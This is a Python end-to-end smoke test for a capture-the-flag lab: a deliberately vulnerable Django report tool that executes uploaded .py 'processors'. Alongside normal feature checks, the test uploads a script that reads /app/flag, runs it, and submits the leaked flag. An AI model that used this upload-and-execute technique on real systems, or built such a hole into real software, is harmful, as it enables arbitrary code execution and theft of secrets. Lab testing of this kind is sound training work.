#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 3（file-upload-python-django）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查且不泄露 Flag
  2. 首页为中文 ReportDesk 报表工作台，含数据文件与处理器上传表单，无题面/Hint/Flag 提交入口
  3. 正常功能：上传 CSV 数据文件、列表展示、预览数据、HTML 转义
  4. 缺失文件上传返回 400
  5. 漏洞链：上传 .py 报表处理器 → 仅上传时不泄露 Flag → 点击生成/运行 → 结果页 stdout 返回 Flag
  6. 上传文件不能通过 /media/ 静态地址直接访问
  7. 正常处理器可运行并返回自身输出，普通 CSV 不能被执行
  8. /verify 错误/缺失/空 Flag 返回 passed=false，漏洞取得的 Flag 返回 passed=true
  9. 漏洞利用后正常 CSV 预览仍可用

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:18003 \
      --expected-flag "flag{dev_file_upload_python_django_2026}"
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
from typing import Any


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def make_opener(follow_redirects: bool = True) -> urllib.request.OpenerDirector:
    handlers: list[Any] = []
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers)


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str, str]:
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(
    opener: urllib.request.OpenerDirector, url: str, payload: dict[str, Any]
) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8"},
    )


def multipart_upload(
    opener: urllib.request.OpenerDirector,
    base: str,
    filename: str,
    content: bytes,
    content_type: str,
) -> tuple[int, dict[str, str], str, str]:
    boundary = "----ReportDeskSmoke" + uuid.uuid4().hex
    parts = [
        f"--{boundary}\r\n".encode("utf-8"),
        (
            f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        ).encode("utf-8"),
        f"Content-Type: {content_type}\r\n\r\n".encode("utf-8"),
        content,
        f"\r\n--{boundary}--\r\n".encode("utf-8"),
    ]
    return call(
        opener,
        "POST",
        f"{base}/upload/",
        data=b"".join(parts),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )


def as_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (ValueError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


def find_run_path(html: str, filename: str) -> str:
    pattern = re.compile(
        r'<td class="name-cell">' + re.escape(filename) + r'</td>'
        r".*?action=\"(/files/\d+/run/)\"",
        re.S,
    )
    match = pattern.search(html)
    return match.group(1) if match else ""


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="file-upload-python-django end-to-end smoke test")
    parser.add_argument(
        "--base-url", default="http://127.0.0.1:8000", help="靶场实例访问地址（默认 http://127.0.0.1:8000）"
    )
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 Flag（调度器注入值）；不填则只校验从漏洞结果中提取到 flag{...} 且 /verify 接受",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected = args.expected_flag
    leak_markers = ["flag{"] + ([expected] if expected else [])
    c = Checker()
    opener = make_opener(True)
    raw_opener = make_opener(False)

    print(f"=== file-upload-python-django smoke test | base={base} | expected_flag={'<provided>' if expected else '<not provided>'} ===")

    # 1-2. 健康检查及 Flag 泄露检查
    status, _, health_body, _ = call(opener, "GET", f"{base}/healthz")
    health = as_json(health_body)
    c.check(
        "healthz returns 200 with status UP",
        status == 200 and health.get("status") == "UP" and health.get("app") == "ReportDesk",
        f"HTTP {status} {health_body.strip()[:120]}",
    )
    c.check(
        "health endpoint does not leak the flag",
        not any(marker in health_body for marker in leak_markers),
        "no flag value in /healthz",
    )

    # 3-5. 首页：业务界面、无题面/Flag 入口、不泄露 Flag
    status, _, home, _ = call(opener, "GET", f"{base}/")
    c.check(
        "home renders Chinese ReportDesk workspace with both upload forms",
        status == 200
        and "<title>工作台 · ReportDesk</title>" in home
        and home.count('action="/upload/"') == 2
        and 'accept=".csv"' in home
        and 'accept=".py"' in home
        and "上传数据文件" in home
        and "上传报表处理器" in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    status, headers, css_body, _ = call(opener, "GET", f"{base}/static/reports/style.css")
    c.check(
        "workspace stylesheet is served to browsers",
        status == 200
        and "text/css" in headers.get("content-type", "").lower()
        and ".topbar" in css_body,
        f"HTTP {status} content-type={headers.get('content-type', '')} bytes={len(css_body.encode('utf-8'))}",
    )
    forbidden = (
        "题目",
        "挑战",
        "hint",
        "flag",
        "cwe-434",
        "a06:2025",
        "owasp",
        "漏洞",
        "分值",
        "verify",
    )
    lowered = home.lower()
    c.check(
        "home contains no challenge hints, scoring or flag submission UI",
        all(token not in lowered for token in forbidden),
        "only business workspace content is rendered",
    )
    c.check(
        "initial home page does not leak the flag",
        not any(marker in home for marker in leak_markers),
        "no flag value in initial HTML",
    )

    # 6-9. 正常功能：上传 CSV、列表、预览、HTML 转义
    csv_content = (
        "区域,销售额,负责人\n"
        "华东大区,1280000,林晓\n"
        "华南大区,960000,周然\n"
        "<script>alert('report')</script>,42,测试\n"
    ).encode("utf-8")
    status, headers, _, _ = multipart_upload(
        raw_opener, base, "quarterly_sales.csv", csv_content, "text/csv"
    )
    location = headers.get("location", "")
    c.check(
        "CSV data file upload is accepted",
        status == 302 and "uploaded=1" in location,
        f"HTTP {status} Location={location}",
    )
    status, _, home, _ = call(opener, "GET", f"{base}/")
    csv_id_match = re.search(r'data-file-id="(\d+)"', home)
    csv_id = int(csv_id_match.group(1)) if csv_id_match else 0
    c.check(
        "uploaded CSV is listed with its original filename",
        status == 200 and "quarterly_sales.csv" in home and csv_id > 0,
        f"HTTP {status} csv_id={csv_id or 'not found'}",
    )
    c.check(
        "uploaded CSV is previewed in the workspace",
        all(token in home for token in ("数据预览", "区域", "销售额", "华东大区", "1280000", "林晓", "华南大区", "周然")),
        "header and data rows rendered",
    )
    c.check(
        "CSV preview HTML-escapes cell content",
        "&lt;script&gt;" in home and "<script>alert('report')</script>" not in home,
        "raw <script> from CSV cell is not rendered",
    )

    # 10. 缺失文件上传
    status, _, body, _ = call(
        raw_opener,
        "POST",
        f"{base}/upload/",
        data=b"note=empty",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    c.check(
        "upload without a file returns 400",
        status == 400 and "请选择要上传的文件" in body,
        f"HTTP {status}",
    )

    # 11-14. 上传 Python 处理器：仅上传、不执行
    exploit_source = 'print(open("/app/flag", encoding="utf-8").read())\n'
    status, headers, _, _ = multipart_upload(
        raw_opener, base, "weekly_digest.py", exploit_source.encode("utf-8"), "text/x-python"
    )
    location = headers.get("location", "")
    c.check(
        "Python processor upload is accepted",
        status == 302 and "uploaded=1" in location,
        f"HTTP {status} Location={location}",
    )
    status, _, home, _ = call(opener, "GET", f"{base}/")
    exploit_run_path = find_run_path(home, "weekly_digest.py")
    c.check(
        "uploaded Python processor is listed with a run action",
        bool(exploit_run_path) and "生成报表" in home,
        f"run action={exploit_run_path or 'not found'}",
    )
    c.check(
        "uploading a processor does not execute it or reveal the flag",
        not any(marker in home for marker in leak_markers),
        "flag absent from dashboard before run",
    )
    status, _, body, _ = call(opener, "GET", f"{base}/media/weekly_digest.py")
    c.check(
        "uploaded files are not exposed by a static or media URL",
        status == 404 and not any(marker in body for marker in leak_markers),
        f"GET /media/weekly_digest.py -> HTTP {status}",
    )

    # 15-16. 正常处理器：上传并运行，输出自身内容且不泄露 Flag
    harmless_source = 'print("报表处理器运行正常")\n'
    status, _, _, _ = multipart_upload(
        raw_opener, base, "summary_report.py", harmless_source.encode("utf-8"), "text/x-python"
    )
    harmless_upload_ok = status == 302
    status, _, home, _ = call(opener, "GET", f"{base}/")
    harmless_run_path = find_run_path(home, "summary_report.py")
    harmless_run_ok = False
    harmless_result_location = ""
    if harmless_upload_ok and harmless_run_path:
        status, headers, _, _ = call(raw_opener, "POST", f"{base}{harmless_run_path}", data=b"")
        harmless_result_location = headers.get("location", "")
        harmless_run_ok = status == 302 and bool(
            re.match(r"^/runs/\d+/$", harmless_result_location)
        )
    c.check(
        "normal report processor runs and redirects to its result",
        harmless_upload_ok and harmless_run_ok,
        f"upload_ok={harmless_upload_ok} run={harmless_run_path or 'not found'} Location={harmless_result_location}",
    )
    if harmless_result_location:
        status, _, harmless_result, _ = call(opener, "GET", f"{base}{harmless_result_location}")
    else:
        status, harmless_result = 0, ""
    c.check(
        "normal processor result shows its stdout without leaking the flag",
        status == 200
        and "报表生成结果" in harmless_result
        and "报表处理器运行正常" in harmless_result
        and not any(marker in harmless_result for marker in leak_markers),
        f"HTTP {status}",
    )

    # 17-19. 漏洞链：点击生成报表 → 运行上传的 .py → stdout 返回 Flag
    if exploit_run_path:
        status, headers, _, _ = call(raw_opener, "POST", f"{base}{exploit_run_path}", data=b"")
        exploit_result_location = headers.get("location", "")
    else:
        status, exploit_result_location = 0, ""
    c.check(
        "uploaded processor can be executed from the workspace",
        status == 302 and bool(re.match(r"^/runs/\d+/$", exploit_result_location)),
        f"HTTP {status} Location={exploit_result_location or '(none)'}",
    )
    if exploit_result_location:
        status, _, exploit_result, _ = call(opener, "GET", f"{base}{exploit_result_location}")
    else:
        status, exploit_result = 0, ""
    c.check(
        "report result page renders after executing the uploaded script",
        status == 200 and "报表生成结果" in exploit_result and "weekly_digest.py" in exploit_result,
        f"HTTP {status}",
    )
    matches = re.findall(r"flag\{[^{}\s<>]+\}", exploit_result)
    extracted = matches[0] if matches else ""
    if expected:
        flag_check_ok = extracted == expected
        flag_detail = f"expected={expected} extracted={extracted or '(none)'}"
    else:
        flag_check_ok = bool(extracted)
        flag_detail = f"extracted={extracted or '(none)'}"
    c.check(
        "executing the uploaded processor leaks the flag via stdout",
        flag_check_ok,
        flag_detail,
    )

    # 20-22. /verify 负例
    for name, payload in (
        ("/verify rejects a wrong flag", {"flag": "flag{definitely_wrong}"}),
        ("/verify treats a missing flag as not passed", {"not_flag": "x"}),
        ("/verify treats an empty flag as not passed", {"flag": ""}),
    ):
        status, _, body, _ = json_post(opener, f"{base}/verify", payload)
        c.check(
            name,
            status == 200 and as_json(body).get("passed") is False,
            f"HTTP {status} {body.strip()}",
        )

    # 23. /verify 正例（使用漏洞输出中实际取得的 Flag）
    if extracted:
        status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
        c.check(
            "/verify accepts the flag obtained through the exploit",
            status == 200 and as_json(body).get("passed") is True,
            f"HTTP {status} {body.strip()}",
        )
    else:
        c.check(
            "/verify accepts the flag obtained through the exploit",
            False,
            "no flag extracted from the report result",
        )

    # 24. 普通 CSV 不能被当作处理器执行
    if csv_id > 0:
        status, _, body, _ = call(raw_opener, "POST", f"{base}/files/{csv_id}/run/", data=b"")
    else:
        status, body = 0, ""
    c.check(
        "non-processor CSV cannot be executed",
        status == 400
        and "无法生成报表" in body
        and not any(marker in body for marker in leak_markers),
        f"HTTP {status}",
    )

    # 25. 漏洞利用后正常功能仍可用
    status, _, home_final, _ = call(opener, "GET", f"{base}/")
    c.check(
        "normal CSV preview still works after the exploit",
        status == 200 and "quarterly_sales.csv" in home_final and "华东大区" in home_final,
        f"HTTP {status}",
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
